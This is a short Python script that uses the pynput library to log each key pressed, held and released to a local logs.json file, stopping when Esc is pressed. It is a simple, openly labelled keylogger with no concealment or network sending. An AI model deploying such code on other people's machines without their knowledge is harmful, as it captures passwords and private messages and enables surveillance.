from pynput import keyboard
import json

key_list = []
x = False
key_strokes = ""

def update_json_file(key_list):
    with open('logs.json', 'w') as file:
        json.dump(key_list, file, indent=4)

def on_press(key):
    global x, key_list

    if x == False:
        key_list.append({'Pressed': str(key)})
        x = True
    else:
        key_list.append({'Held': str(key)})

    update_json_file(key_list)

def on_release(key):
    global x, key_list

    key_list.append({'Released': str(key)})

    if x == True:
        x = False

    update_json_file(key_list)

    if key == keyboard.Key.esc:
        print("Stopping...")
        return False

print("[+] Running program...\n[!] Saving logs in 'logs.json'")

with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as listener:
    listener.join()
